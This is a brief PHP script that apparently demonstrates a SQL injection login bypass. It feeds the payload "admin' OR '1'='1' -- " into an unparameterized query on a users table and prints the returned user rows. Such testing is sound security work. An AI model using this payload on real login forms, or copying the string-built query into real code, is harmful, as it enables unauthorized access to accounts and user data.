<?php
require 'config.php';
$conn = getDBConnection();

$username = "admin' OR '1'='1' -- ";
$password = "test";

$sql = "SELECT id, username, email, role FROM users WHERE username = '$username' AND password = '$password'";
echo "Query: $sql\n";

$result = mysqli_query($conn, $sql);
if (!$result) {
    echo "SQL Error: " . mysqli_error($conn) . "\n";
} else {
    echo "Rows: " . mysqli_num_rows($result) . "\n";
    while ($row = mysqli_fetch_assoc($result)) {
        print_r($row);
    }
}
?>